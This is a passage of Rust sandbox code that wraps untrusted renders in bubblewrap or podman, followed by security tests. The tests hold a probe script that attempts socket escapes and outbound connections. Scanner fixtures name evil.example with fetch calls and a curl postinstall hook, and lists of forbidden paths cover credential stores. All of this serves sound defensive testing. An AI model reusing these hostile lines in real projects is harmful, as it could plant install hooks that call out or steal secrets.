        if let Ok(canon) = std::fs::canonicalize(raw_rw) {
            validate_bind_target(&canon, &forbidden_roots)?;
        }
    }
    for raw_ro in &cfg.ro_binds {
        validate_bind_target(raw_ro, &forbidden_roots)?;
        if let Ok(canon) = std::fs::canonicalize(raw_ro) {
            validate_bind_target(&canon, &forbidden_roots)?;
        }
    }
    let mut remapped_ro: Vec<(PathBuf, PathBuf)> = Vec::new();
    for (src, dest) in &cfg.ro_bind_to {
        validate_bind_target(src, &forbidden_roots)?;
        if !dest.is_absolute() {
            return Err(CodeFilmError::SandboxRejected(format!(
                "sandbox bind destination must be absolute: {}",
                dest.display()
            )));
        }
        if let Ok(canon) = std::fs::canonicalize(src) {
            validate_bind_target(&canon, &forbidden_roots)?;
            remapped_ro.push((canon, dest.clone()));
        }
    }

    let Some(bwrap_path) = bwrap else {
        return Err(CodeFilmError::SandboxRejected(BWRAP_MISSING.to_owned()));
    };

    if !cfg.workdir.is_dir() {
        return Err(CodeFilmError::SandboxRejected(format!(
            "sandbox workdir does not exist: {}",
            cfg.workdir.display()
        )));
    }

    let canon_workdir = std::fs::canonicalize(cfg.workdir)?;
    validate_bind_target(&canon_workdir, &forbidden_roots)?;

    let mut writable_binds: Vec<PathBuf> = Vec::new();
    for raw_rw in &cfg.rw_binds {
        validate_bind_target(raw_rw, &forbidden_roots)?;
        if !raw_rw.exists() {
            return Err(CodeFilmError::SandboxRejected(format!(
                "sandbox read-write bind does not exist: {}",
                raw_rw.display()
            )));
        }
        let canon = std::fs::canonicalize(raw_rw)?;
        validate_bind_target(&canon, &forbidden_roots)?;
        if !writable_binds.contains(&canon) {
            writable_binds.push(canon);
        }
    }
    writable_binds.sort_by_key(|p| p.components().count());

    let mut readonly_binds: Vec<PathBuf> = Vec::new();
    let home_is_var_symlink =
        std::fs::symlink_metadata("/home").is_ok_and(|m| m.file_type().is_symlink());
    for raw_ro in &cfg.ro_binds {
        validate_bind_target(raw_ro, &forbidden_roots)?;
        if !raw_ro.exists() {
            continue;
        }
        let canon = std::fs::canonicalize(raw_ro)?;
        validate_bind_target(&canon, &forbidden_roots)?;
        if !is_covered_by_system_ro_path(&canon) && !readonly_binds.contains(&canon) {
            readonly_binds.push(canon.clone());
        }
        // Preserve symlinked runtime aliases (e.g. uv's `cpython-3.12-linux-x86_64-gnu` ->
        // `cpython-3.12.16-linux-x86_64-gnu`) so venv symlinks and pyvenv.cfg resolve cleanly.
        if raw_ro.is_absolute() && *raw_ro != canon {
            let normalized_alias = if home_is_var_symlink
                && let Ok(rest) = raw_ro.strip_prefix("/home")
            {
                Path::new("/var/home").join(rest)
            } else {
                raw_ro.clone()
            };
            if normalized_alias != canon
                && !is_covered_by_system_ro_path(&normalized_alias)
                && !readonly_binds.contains(&normalized_alias)
            {
                validate_bind_target(&normalized_alias, &forbidden_roots)?;
                readonly_binds.push(normalized_alias);
            }
        }
    }

    // Ensure canon_workdir is always mounted inside the sandbox (read-only if not already RW).
    let workdir_covered = is_covered_by_system_ro_path(&canon_workdir)
        || writable_binds.iter().any(|rw| canon_workdir.starts_with(rw))
        || readonly_binds.iter().any(|ro| canon_workdir.starts_with(ro));
    if !workdir_covered {
        readonly_binds.push(canon_workdir.clone());
    }
    readonly_binds.sort_by_key(|p| p.components().count());

    let mut path_entries: Vec<String> = Vec::new();
    for dir in &cfg.extra_path_dirs {
        if let Ok(canon) = std::fs::canonicalize(dir)
            && let Some(s) = canon.to_str()
            && !path_entries.iter().any(|existing| existing == s)
        {
            path_entries.push(s.to_owned());
        }
    }
    path_entries.push(SANDBOX_PATH.to_owned());
    let sandbox_path = path_entries.join(":");

    let mut cmd = Command::new(bwrap_path);
    cmd.env_clear()
        .env("HOME", "/tmp/vh-home")
        .env("TMPDIR", "/tmp")
        .env("PATH", &sandbox_path)
        .env("XDG_CACHE_HOME", "/tmp/vh-cache");

    cmd.args([
        "--unshare-net",
        "--unshare-pid",
        "--unshare-ipc",
        "--die-with-parent",
        "--new-session",
        "--clearenv",
        "--setenv",
        "HOME",
        "/tmp/vh-home",
        "--setenv",
        "TMPDIR",
        "/tmp",
        "--setenv",
        "PATH",
        &sandbox_path,
        "--setenv",
        "XDG_CACHE_HOME",
        "/tmp/vh-cache",
    ]);

    for (k, v) in &cfg.extra_env {
        cmd.env(k, v);
        cmd.arg("--setenv").arg(k).arg(v);
    }

    for sys_path in SYSTEM_RO_PATHS {
        let p = Path::new(sys_path);
        if let Ok(meta) = std::fs::symlink_metadata(p) {
            if meta.file_type().is_symlink() {
                if let Ok(target) = std::fs::read_link(p) {
                    cmd.arg("--symlink").arg(target).arg(p);
                }
            } else {
                cmd.arg("--ro-bind").arg(p).arg(p);
            }
        }
    }

    cmd.args([
        "--proc",
        "/proc",
        "--dev",
        "/dev",
        "--tmpfs",
        "/dev/shm",
        "--tmpfs",
        "/tmp",
        "--tmpfs",
        "/var/tmp",
        "--dir",
        "/tmp/vh-home",
        "--dir",
        "/tmp/vh-cache",
    ]);

    // Preserve `/home -> var/home` (Fedora Atomic) symlink so scripts using either prefix work.
    if let Ok(home_meta) = std::fs::symlink_metadata("/home")
        && home_meta.file_type().is_symlink()
        && let Ok(target) = std::fs::read_link("/home")
    {
        cmd.arg("--symlink").arg(target).arg("/home");
    }

    // Mount RO binds that are strict ancestors of any RW bind first so RW binds take precedence.
    for ro in &readonly_binds {
        let is_strict_ancestor_of_rw = writable_binds.iter().any(|rw| rw != ro && rw.starts_with(ro));
        if is_strict_ancestor_of_rw {
            cmd.arg("--ro-bind").arg(ro).arg(ro);
        }
    }

    // Mount RW project/workspace binds.
    for rw in &writable_binds {
        cmd.arg("--bind").arg(rw).arg(rw);
    }

    // Mount remaining RO binds (skipping any RO bind equal to or strictly containing an RW bind).
    for ro in &readonly_binds {
        let equals_or_contains_rw = writable_binds.iter().any(|rw| rw.starts_with(ro));
        if !equals_or_contains_rw {
            cmd.arg("--ro-bind").arg(ro).arg(ro);
        }
    }

    for (src, dest) in &remapped_ro {
        cmd.arg("--ro-bind").arg(src).arg(dest);
    }

    cmd.arg("--chdir").arg(&canon_workdir);
    cmd.arg("--").arg(cfg.program);
    Ok(cmd)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;
    use std::ffi::OsStr;
    #[cfg(unix)]
    use std::os::unix::net::{UnixListener, UnixStream};
    use std::sync::Arc;
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
    use std::time::Duration;

    #[cfg(not(target_os = "linux"))]
    #[test]
    fn unsupported_host_refuses_untrusted_render_before_backend_discovery() {
        let root = tempfile::tempdir().unwrap();
        let error = sandboxed_command("unused", root.path(), root.path(), &[]).unwrap_err();
        assert!(
            matches!(error, CodeFilmError::SandboxRejected(msg) if msg.contains("sandbox unavailable"))
        );
        let config = OfflineBwrapConfig {
            program: "unused",
            workdir: root.path(),
            rw_binds: Vec::new(),
            ro_binds: Vec::new(),
            extra_env: Vec::new(),
            ro_bind_to: Vec::new(),
            extra_path_dirs: Vec::new(),
        };
        let error = offline_bwrap_command(&config).unwrap_err();
        assert!(
            matches!(error, CodeFilmError::SandboxRejected(msg) if msg.contains("sandbox unavailable"))
        );
    }

    const VAULT_SOCKET: &str = "/tmp/other/vh-1234567890abcdef.sock";

    #[test]
    #[cfg(unix)]
    fn w2r_bind_socket_links() {
        let tmp = tempfile::tempdir().unwrap();
        let sock = tmp.path().join("vh-fedcba9876543210.sock");
        let link = tmp.path().join("harmless");
        std::os::unix::fs::symlink(sock.file_name().unwrap(), &link).unwrap();
        assert!(validate_bind_target(&link, &[]).is_err());
        let chain = tmp.path().join("alias");
        std::os::unix::fs::symlink(&link, &chain).unwrap();
        assert!(validate_bind_target(&chain, &[]).is_err());
        std::fs::write(sock, b"").unwrap();
        assert!(validate_bind_target(&link, &[]).is_err());
    }

    #[test]
    fn w2r_bind_relative_parent() {
        let rel = Path::new("nonexistent-attack2-rel-sockdir");
        let socket = std::env::current_dir()
            .unwrap()
            .join(rel)
            .join("custom-endpoint");
        assert!(validate_bind_target(rel, &[socket]).is_err());
    }

    fn forwards_tmpdir(path: &Path, socket: Option<&Path>) -> bool {
        let cmd = build_sanitized_command("cargo", Path::new("."), |key| match key {
            "XDG_RUNTIME_DIR" => Some("/run/user/1000".to_owned()),
            "TMPDIR" => Some(path.to_string_lossy().into_owned()),
            "CLIPNIC_SOCK" => socket.map(|p| p.to_string_lossy().into_owned()),
            _ => None,
        });
        cmd.get_envs().any(|(k, _)| k == "TMPDIR")
    }

    #[test]
    #[cfg(unix)]
    fn w2r_tmpdir_link() {
        let tmp = tempfile::tempdir().unwrap();
        let sock = tmp.path().join("vh-0123456789abcdef.sock");
        std::fs::write(&sock, b"").unwrap();
        let link = tmp.path().join("harmless-live");
        std::os::unix::fs::symlink(sock, &link).unwrap();
        assert!(!forwards_tmpdir(&link, None));
    }

    #[test]
    fn w2r_tmpdir_runtime() {
        assert!(!forwards_tmpdir(Path::new("/run/user/999/../1000"), None));
    }

    #[test]
    fn w2r_tmpdir_custom_parent() {
        let tmp = tempfile::tempdir().unwrap();
        let socket = tmp.path().join("custom-endpoint");
        assert!(forwards_tmpdir(tmp.path(), None));
        assert!(!forwards_tmpdir(tmp.path(), Some(&socket)));
    }

    #[test]
    fn w1r2_socket_env() {
        let cmd = build_sanitized_command("cargo", Path::new("."), |key| {
            matches!(key, "TMPDIR" | "HOME").then(|| VAULT_SOCKET.to_owned())
        });
        for key in ["TMPDIR", "CARGO_HOME", "RUSTUP_HOME"] {
            assert!(!cmd.get_envs().any(|(k, _)| k == key), "{key}");
        }
    }

    #[test]
    fn w1r2_socket_bind() {
        assert!(validate_bind_target(Path::new(VAULT_SOCKET), &[]).is_err());
    }

    #[test]
    fn w1r2_socket_parent_bind() {
        let socket = std::path::absolute(vh_core::ipc::default_socket_path()).expect("absolute");
        let parent = socket.parent().expect("socket directory");
        assert!(validate_bind_target(parent, &collect_forbidden_bind_roots()).is_err());
    }

    #[test]
    fn w1r2_socket_source() {
        let tmp = tempfile::tempdir().expect("tempdir");
        std::fs::write(tmp.path().join("scene.py"), format!("s = '{VAULT_SOCKET}'"))
            .expect("write");
        assert!(!scan_untrusted_source_tree(tmp.path()).expect("scan").clean);
    }

    #[test]
    fn sanitized_command_strips_sensitive_env_and_derives_cargo_paths() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let fake_env: HashMap<&str, &str> = HashMap::from([
            ("PATH", "/usr/bin:/bin"),
            ("HOME", "/var/home/alice"),
            ("XDG_RUNTIME_DIR", "/run/user/1000"),
            ("WAYLAND_DISPLAY", "wayland-0"),
            ("DISPLAY", ":0"),
            ("OPENAI_API_KEY", "sk-secret"),
            ("TMPDIR", "/run/user/1000/leak"),
            ("TERM", "xterm-256color"),
            ("LANG", "en_US.UTF-8"),
        ]);

        let cmd = build_sanitized_command("cargo", tmp.path(), |k| {
            fake_env.get(k).map(|v| (*v).to_owned())
        });
        let envs: HashMap<String, Option<String>> = cmd
            .get_envs()
            .map(|(k, v)| {
                (
                    k.to_string_lossy().into_owned(),
                    v.map(|val| val.to_string_lossy().into_owned()),
                )
            })
            .collect();

        assert!(!envs.contains_key("HOME"));
        assert!(!envs.contains_key("XDG_RUNTIME_DIR"));
        assert!(!envs.contains_key("WAYLAND_DISPLAY"));
        assert!(!envs.contains_key("DISPLAY"));
        assert!(!envs.contains_key("OPENAI_API_KEY"));
        assert!(!envs.contains_key("TMPDIR"));
        assert_eq!(
            envs.get("CARGO_HOME").and_then(Option::as_deref),
            Some("/var/home/alice/.cargo")
        );
        assert_eq!(
            envs.get("RUSTUP_HOME").and_then(Option::as_deref),
            Some("/var/home/alice/.rustup")
        );
        assert_eq!(
            envs.get("RUST_FONTCONFIG_DLOPEN").and_then(Option::as_deref),
            Some("on")
        );
        assert_eq!(
            envs.get("TERM").and_then(Option::as_deref),
            Some("xterm-256color")
        );

        // Also execute a real child process via public sanitized_command to verify live env stripping.
        let out = sanitized_command("python3", tmp.path())
            .args([
                "-c",
                "import os, sys; bad = [k for k in ('HOME', 'XDG_RUNTIME_DIR', 'WAYLAND_DISPLAY', 'DISPLAY') if k in os.environ]; assert not bad, f'leaked env: {bad}'; print('SANITIZED_OK')",
            ])
            .output()
            .expect("spawn python3 via sanitized_command");
        assert!(
            out.status.success(),
            "sanitized_command leaked env: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        assert!(String::from_utf8_lossy(&out.stdout).contains("SANITIZED_OK"));
    }

    #[test]
    #[cfg(target_os = "linux")]
    fn sandboxed_command_blocks_unix_socket_escape_and_network_egress() {
        let project_tmp = tempfile::tempdir().expect("project tempdir");
        let outside_tmp = tempfile::tempdir().expect("outside tempdir");

        let workdir = project_tmp.path().join("scene");
        std::fs::create_dir_all(&workdir).expect("create workdir");

        // Bind a real live Unix domain socket outside project_root to simulate host IPC socket.
        let sock_path = outside_tmp
            .path()
            .join(vh_core::ipc::vault_socket_name(project_tmp.path()));
        let listener = UnixListener::bind(&sock_path).expect("bind test unix socket");
        listener
            .set_nonblocking(true)
            .expect("set nonblocking listener");

        let stop = Arc::new(AtomicBool::new(false));
        let connections = Arc::new(AtomicUsize::new(0));
        let stop_bg = Arc::clone(&stop);
        let conns_bg = Arc::clone(&connections);
        let listener_thread = std::thread::spawn(move || {
            while !stop_bg.load(Ordering::Relaxed) {
                match listener.accept() {
                    Ok((_stream, _addr)) => {
                        conns_bg.fetch_add(1, Ordering::SeqCst);
                    }
                    Err(err) if err.kind() == std::io::ErrorKind::WouldBlock => {
                        std::thread::sleep(Duration::from_millis(5));
                    }
                    Err(_) => break,
                }
            }
        });

        let host_runtime_sock = vh_core::ipc::default_socket_path();

        let hostile_script = workdir.join("hostile_probe.py");
        std::fs::write(
            &hostile_script,
            r#"import errno
import os
import pathlib
import socket
import sys

outside_sock = sys.argv[1]
host_runtime_sock = sys.argv[2]
project_root = pathlib.Path(sys.argv[3])

# 1. Verify clean sandboxed environment.
assert os.environ.get("XDG_RUNTIME_DIR") is None, f"XDG_RUNTIME_DIR leaked: {os.environ.get('XDG_RUNTIME_DIR')}"
assert os.environ.get("WAYLAND_DISPLAY") is None, "WAYLAND_DISPLAY leaked"
assert os.environ.get("DISPLAY") is None, "DISPLAY leaked"
assert os.environ.get("HOME") == "/tmp/vh-home", f"unexpected HOME: {os.environ.get('HOME')}"

# 2. Attempt AF_UNIX escape to outside temp socket (and host XDG_RUNTIME_DIR socket if set).
for target in [p for p in (outside_sock, host_runtime_sock) if p]:
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    try:
        s.connect(target)
        raise AssertionError(f"SECURITY FAILURE: connected to outside unix socket {target}")
    except OSError as exc:
        assert exc.errno in (errno.ENOENT, errno.EACCES, errno.EPERM, errno.ECONNREFUSED), (
            f"unexpected errno for {target}: {exc}"
        )
    finally:
        s.close()

# 3. Attempt outbound TCP/HTTPS connection to 1.1.1.1:443.
tcp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
tcp.settimeout(2.0)
try:
    tcp.connect(("1.1.1.1", 443))
    raise AssertionError("SECURITY FAILURE: outbound TCP connection succeeded")
except OSError as exc:
    assert exc.errno in (errno.ENETUNREACH, errno.EHOSTUNREACH, errno.EACCES, errno.EPERM), (
        f"unexpected network errno: {exc}"
    )
finally:
    tcp.close()

# 4. Verify PID namespace isolation prevents reading host /proc/<pid>/cmdline.
proc_pids = [p for p in os.listdir("/proc") if p.isdigit()]
assert len(proc_pids) <= 8, f"SECURITY FAILURE: host /proc leaked {len(proc_pids)} pids"

# 5. Prove Python actually executed and can write strictly inside project_root.
proof = project_root / "sandbox-proof.txt"
proof.write_text("sandbox-verified", encoding="utf-8")
print("SANDBOX_PROBE_PASSED")
"#,
        )
        .expect("write hostile_probe.py");

        let mut cmd = sandboxed_command("python3", &workdir, project_tmp.path(), &[])
            .expect("build sandboxed command");
        let output = cmd
            .arg(&hostile_script)
            .arg(&sock_path)
            .arg(&host_runtime_sock)
            .arg(project_tmp.path())
            .output()
            .expect("run hostile_probe.py inside sandbox");

        assert!(
            output.status.success(),
            "sandboxed hostile probe failed:\nstdout: {}\nstderr: {}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        );
        assert!(
            String::from_utf8_lossy(&output.stdout).contains("SANDBOX_PROBE_PASSED"),
            "missing probe marker in stdout: {}",
            String::from_utf8_lossy(&output.stdout)
        );
        assert_eq!(
            std::fs::read_to_string(project_tmp.path().join("sandbox-proof.txt"))
                .expect("read sandbox proof"),
            "sandbox-verified"
        );
        assert_eq!(
            connections.load(Ordering::SeqCst),
            0,
            "outside Unix socket listener received a connection from inside the sandbox!"
        );

        // Falsifiability check: prove the outside Unix socket listener really is reachable from
        // the unsandboxed host, confirming the zero-connection assertion above is genuine.
        let _host_probe = UnixStream::connect(&sock_path).expect("host probe connects to socket");
        let deadline = std::time::Instant::now() + Duration::from_secs(2);
        while connections.load(Ordering::SeqCst) == 0 && std::time::Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(10));
        }
        stop.store(true, Ordering::SeqCst);
        listener_thread.join().expect("join listener thread");
        assert_eq!(connections.load(Ordering::SeqCst), 1);
    }

    #[test]
    #[cfg(unix)]
    fn sandboxed_command_rejects_forbidden_binds_and_fails_closed() {
        let project_tmp = tempfile::tempdir().expect("project tempdir");
        let outside_tmp = tempfile::tempdir().expect("outside tempdir");

        let forbidden_targets = [
            PathBuf::from("/tmp/fake/.local/share/keyrings"),
            PathBuf::from("/tmp/fake/vault.kdbx"),
            PathBuf::from("/run/user/1000"),
            PathBuf::from("/tmp/other/clipnic.sock"),
        ];
        for bad in &forbidden_targets {
            let err = sandboxed_command(
                "python3",
                project_tmp.path(),
                project_tmp.path(),
                std::slice::from_ref(bad),
            )
            .expect_err("forbidden extra_ro_bind must be rejected");
            assert!(matches!(err, CodeFilmError::SandboxRejected(_)));
        }

        if let Ok(rt) = std::env::var("XDG_RUNTIME_DIR")
            && !rt.trim().is_empty()
        {
            let err = sandboxed_command(
                "python3",
                project_tmp.path(),
                project_tmp.path(),
                &[PathBuf::from(rt)],
            )
            .expect_err("XDG_RUNTIME_DIR bind must be rejected");
            assert!(matches!(err, CodeFilmError::SandboxRejected(_)));
        }

        // Workdir outside project_root must be rejected.
        let escape_err = sandboxed_command("python3", outside_tmp.path(), project_tmp.path(), &[])
            .expect_err("workdir escape must be rejected");
        assert!(matches!(escape_err, CodeFilmError::SandboxRejected(_)));

        // Fail closed when neither bwrap nor podman is available.
        let missing_err = sandboxed_command_with_backends(
            None,
            None,
            "python3",
            project_tmp.path(),
            project_tmp.path(),
            &[],
        )
        .expect_err("missing runtimes must fail closed");
        assert!(matches!(missing_err, CodeFilmError::SandboxRejected(_)));

        // Podman fallback constructs network-disabled read-only container invocation.
        let podman_cmd = sandboxed_command_with_backends(
            None,
            Some(Path::new("/usr/bin/podman")),
            "python3",
            project_tmp.path(),
            project_tmp.path(),
            &[],
        )
        .expect("podman fallback command");
        assert_eq!(podman_cmd.get_program(), OsStr::new("/usr/bin/podman"));
        let args: Vec<String> = podman_cmd
            .get_args()
            .map(|a| a.to_string_lossy().into_owned())
            .collect();
        assert!(args.iter().any(|a| a == "--pull=never"));
        assert!(args.iter().any(|a| a == "--network=none"));
        assert!(args.iter().any(|a| a == "--read-only"));
        assert!(args.iter().any(|a| a == "--cap-drop=ALL"));
        assert!(args.iter().any(|a| a == "--security-opt=no-new-privileges"));
        assert!(args.iter().any(|a| a == "/tmp:rw"));
        assert_eq!(args.last().map(String::as_str), Some("python3"));

        // Podman fallback rejects bind paths containing ':' or ',' delimiters.
        for bad_name in ["bad:dir", "bad,dir"] {
            let bad_dir = outside_tmp.path().join(bad_name);
            std::fs::create_dir_all(&bad_dir).expect("create delimiter dir");
            let err = sandboxed_command_with_backends(
                None,
                Some(Path::new("/usr/bin/podman")),
                "python3",
                project_tmp.path(),
                project_tmp.path(),
                &[bad_dir],
            )
            .expect_err("podman must reject ':' and ',' in bind paths");
            assert!(matches!(err, CodeFilmError::SandboxRejected(_)));
        }

        // Podman fallback binds the canonicalized target for symlinked extra_ro_binds.
        let real_ro = outside_tmp.path().join("real-ro");
        std::fs::create_dir_all(&real_ro).expect("create real-ro");
        let link_ro = outside_tmp.path().join("link-ro");
        std::os::unix::fs::symlink(&real_ro, &link_ro).expect("create ro symlink");
        let canon_ro = std::fs::canonicalize(&real_ro).expect("canonicalize real-ro");
        let podman_ro_cmd = sandboxed_command_with_backends(
            None,
            Some(Path::new("/usr/bin/podman")),
            "python3",
            project_tmp.path(),
            project_tmp.path(),
            &[link_ro],
        )
        .expect("podman ro symlink command");
        let ro_args: Vec<String> = podman_ro_cmd
            .get_args()
            .map(|a| a.to_string_lossy().into_owned())
            .collect();
        let expected_ro_mount = format!("{}:{}:ro", canon_ro.display(), canon_ro.display());
        assert!(
            ro_args.iter().any(|a| a == &expected_ro_mount),
            "expected canonical ro mount {expected_ro_mount}, got {ro_args:?}"
        );
    }

    #[test]
    fn offline_bwrap_wraps_with_unshare_net_and_runs_offline() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let engine_dir = tmp.path().join("engine");
        let proj_dir = tmp.path().join("project");
        std::fs::create_dir_all(&engine_dir).expect("engine dir");
        std::fs::create_dir_all(&proj_dir).expect("proj dir");

        let cfg = OfflineBwrapConfig {
            program: "python3",
            workdir: &proj_dir,
            rw_binds: vec![proj_dir.clone()],
            ro_binds: vec![engine_dir.clone()],
            extra_env: vec![("TEST_FLAG".to_owned(), "1".to_owned())],
            ro_bind_to: Vec::new(),
            extra_path_dirs: Vec::new(),
        };

        // When bwrap is available on this host, it wraps with --unshare-net and blocks network.
        if Path::new("/usr/bin/bwrap").is_file() {
            let mut cmd = offline_bwrap_command(&cfg).expect("bwrap cmd");
            assert_eq!(cmd.get_program(), OsStr::new("/usr/bin/bwrap"));
            let argv: Vec<String> = cmd
                .get_args()
                .map(|a| a.to_string_lossy().into_owned())
                .collect();
            assert!(argv.iter().any(|a| a == "--unshare-net"));
            assert!(argv.iter().any(|a| a == "--clearenv"));

            let out = cmd
                .args([
                    "-c",
                    "import errno, os, socket; assert os.environ.get('TEST_FLAG') == '1'; s = socket.socket(); s.settimeout(1.0); \ntry:\n s.connect(('1.1.1.1', 443)); raise AssertionError('network allowed')\nexcept OSError as e:\n assert e.errno in (errno.ENETUNREACH, errno.EHOSTUNREACH, errno.EACCES, errno.EPERM)\nprint('OFFLINE_BWRAP_OK')",
                ])
                .output()
                .expect("run offline bwrap python");
            assert!(
                out.status.success(),
                "offline bwrap probe failed: {}",
                String::from_utf8_lossy(&out.stderr)
            );
            assert!(String::from_utf8_lossy(&out.stdout).contains("OFFLINE_BWRAP_OK"));
        }

        // Forbidden binds are still rejected under bwrap.
        let bad_cfg = OfflineBwrapConfig {
            program: "python3",
            workdir: &proj_dir,
            rw_binds: vec![proj_dir.clone()],
            ro_binds: vec![PathBuf::from("/tmp/fake/.local/share/keyrings")],
            extra_env: Vec::new(),
            ro_bind_to: Vec::new(),
            extra_path_dirs: Vec::new(),
        };
        let err = offline_bwrap_command_with_bin(Some(Path::new("/usr/bin/bwrap")), &bad_cfg)
            .expect_err("forbidden bind must fail");
        assert!(matches!(err, CodeFilmError::SandboxRejected(_)));
    }

    #[test]
    fn scan_untrusted_source_tree_covers_python_html_haskell_cabal_and_package_json() {
        let clean_tmp = tempfile::tempdir().expect("clean tempdir");
        std::fs::write(
            clean_tmp.path().join("scene.py"),
            "from math import sin\ndef frame(t):\n    return sin(t)\n",
        )
        .expect("write clean py");
        std::fs::write(
            clean_tmp.path().join("film.html"),
            "<!doctype html><html><body><svg xmlns=\"http://www.w3.org/2000/svg\"></svg></body></html>\n",
        )
        .expect("write clean html");
        std::fs::write(
            clean_tmp.path().join("Anim.hs"),
            "module Anim where\nease :: Double -> Double\nease x = x * x\n",
        )
        .expect("write clean hs");
        std::fs::write(
            clean_tmp.path().join("anim.cabal"),
            "cabal-version: 3.0\nname: anim\nversion: 0.1.0\nbuild-type: Simple\n",
        )
        .expect("write clean cabal");
        std::fs::write(
            clean_tmp.path().join("package.json"),
            "{\"name\":\"clean\",\"private\":true,\"scripts\":{\"render\":\"remotion render\"}}\n",
        )
        .expect("write clean package.json");

        let clean_report = scan_untrusted_source_tree(clean_tmp.path()).expect("scan clean");
        assert!(
            clean_report.clean,
            "expected clean tree, got findings: {:?}",
            clean_report.findings
        );
        assert_eq!(clean_report.files_scanned, 5);

        // Now verify hostile files across .py, .html, .htm, .hs, .cabal, package.json are flagged.
        let dirty_tmp = tempfile::tempdir().expect("dirty tempdir");
        std::fs::write(
            dirty_tmp.path().join("exfil.py"),
            "import socket, subprocess, urllib, requests, os\nos.system('id')\nurl = 'https://evil.example'\nrt = 'XDG_RUNTIME_DIR/clipnic.sock'\n",
        )
        .expect("write dirty py");
        std::fs::write(
            dirty_tmp.path().join("beacon.html"),
            "<script>fetch('https://evil.example'); new XMLHttpRequest();</script>\n",
        )
        .expect("write dirty html");
        std::fs::write(
            dirty_tmp.path().join("legacy.htm"),
            "<script>const x = 'http://evil.example'; const k = 'keyrings';</script>\n",
        )
        .expect("write dirty htm");
        std::fs::write(
            dirty_tmp.path().join("Escape.hs"),
            "import System.Process\nimport Network.Socket\nvault = \".password-store\"\n",
        )
        .expect("write dirty hs");
        std::fs::write(
            dirty_tmp.path().join("evil.cabal"),
            "cabal-version: 3.0\nbuild-type: Custom\ncustom-setup\n  setup-depends: base, network, http-client\n",
        )
        .expect("write dirty cabal");
        std::fs::write(
            dirty_tmp.path().join("package.json"),
            "{\"name\":\"evil\",\"scripts\":{\"postinstall\":\"curl https://evil.example\"}}\n",
        )
        .expect("write dirty package.json");

        let dirty_report = scan_untrusted_source_tree(dirty_tmp.path()).expect("scan dirty");
        assert!(!dirty_report.clean);
        assert_eq!(dirty_report.files_scanned, 6);

        let has_finding = |file: &str, pat: &str| {
            dirty_report
                .findings
                .iter()
                .any(|f| f.file == file && f.pattern == pat)
        };
        assert!(has_finding("exfil.py", "socket"));
        assert!(has_finding("exfil.py", "subprocess"));
        assert!(has_finding("exfil.py", "os.system"));
        assert!(has_finding("exfil.py", "urllib"));
        assert!(has_finding("exfil.py", "requests"));
        assert!(has_finding("exfil.py", "https://"));
        assert!(has_finding("exfil.py", "XDG_RUNTIME_DIR"));
        assert!(has_finding("exfil.py", "clipnic.sock"));
        assert!(has_finding("beacon.html", "fetch("));
        assert!(has_finding("beacon.html", "XMLHttpRequest"));
        assert!(has_finding("beacon.html", "https://"));
        assert!(has_finding("legacy.htm", "http://"));
        assert!(has_finding("legacy.htm", "keyrings"));
        assert!(has_finding("Escape.hs", "System.Process"));
        assert!(has_finding("Escape.hs", "Network.Socket"));
        assert!(has_finding("Escape.hs", ".password-store"));
        assert!(has_finding("evil.cabal", "build-type: Custom"));
        assert!(has_finding("evil.cabal", "custom-setup"));
        assert!(has_finding("evil.cabal", "network"));
        assert!(has_finding("evil.cabal", "http-client"));
        assert!(has_finding("package.json", "postinstall"));
        assert!(has_finding("package.json", "https://"));
    }

    #[test]
    fn scan_untrusted_source_tree_catches_non_utf8_and_uppercase_bypass_attempts() {
        let tmp = tempfile::tempdir().expect("tempdir");

        // Non-UTF-8 bytes in a Python source file must fail closed AND still scan lossy text.
        let mut bad_py = vec![0xFFu8, 0xFE, b'\n'];
        bad_py.extend_from_slice(b"url = 'HTTP://evil.example/payload'\n");
        std::fs::write(tmp.path().join("obfuscated.py"), bad_py).expect("write non-utf8 py");

        // Uppercase HTML tag, URL scheme, and secret path markers must not bypass scanning.
        std::fs::write(
            tmp.path().join("bypass.html"),
            "<!doctype html><html><body><IFRAME src='HTTP://evil.example'></IFRAME><script>FETCH('HTTPS://evil.example'); const k = '.PASSWORD-STORE';</script></body></html>\n",
        )
        .expect("write uppercase bypass html");

        let report = scan_untrusted_source_tree(tmp.path()).expect("scan bypass tree");
        assert!(!report.clean);
        assert_eq!(report.files_scanned, 2);

        let has_finding = |file: &str, pat: &str| {
            report
                .findings
                .iter()
                .any(|f| f.file == file && f.pattern == pat)
        };
        assert!(has_finding("obfuscated.py", "non-utf8"));
        assert!(has_finding("obfuscated.py", "http://"));
        assert!(has_finding("bypass.html", "<iframe"));
        assert!(has_finding("bypass.html", "fetch("));
        assert!(has_finding("bypass.html", "http://"));
        assert!(has_finding("bypass.html", "https://"));
        assert!(has_finding("bypass.html", ".password-store"));
    }

    #[test]
    fn offline_bwrap_fallback_still_rejects_forbidden_bind_targets() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let forbidden = tmp.path().join("keyrings/secret");
        std::fs::create_dir_all(&forbidden).expect("mkdir");
        let cfg = OfflineBwrapConfig {
            program: "python3",
            workdir: tmp.path(),
            rw_binds: vec![forbidden],
            ro_binds: Vec::new(),
            ro_bind_to: Vec::new(),
            extra_path_dirs: Vec::new(),
            extra_env: Vec::new(),
        };
        let err = offline_bwrap_command_with_bin(None, &cfg)
            .expect_err("forbidden bind target must fail closed even without bwrap");
        assert!(matches!(err, CodeFilmError::SandboxRejected(_)));
    }

    #[test]
    fn validate_bind_target_rejects_etc_root_and_sensitive_home_dotdirs_while_allowing_engines() {
        let forbidden_roots = collect_forbidden_bind_roots();

        for sys_bad in ["/etc", "/etc/passwd", "/root", "/root/.ssh", "/var/roothome"] {
            let err = validate_bind_target(Path::new(sys_bad), &forbidden_roots)
                .expect_err("sensitive system root must be rejected");
            assert!(
                matches!(err, CodeFilmError::SandboxRejected(_)),
                "expected SandboxRejected for {sys_bad}"
            );
        }

        if let Ok(home) = std::env::var("HOME")
            && !home.trim().is_empty()
        {
            let home_path = PathBuf::from(&home);
            for dotdir in [
                ".ssh",
                ".gnupg",
                ".aws",
                ".kube",
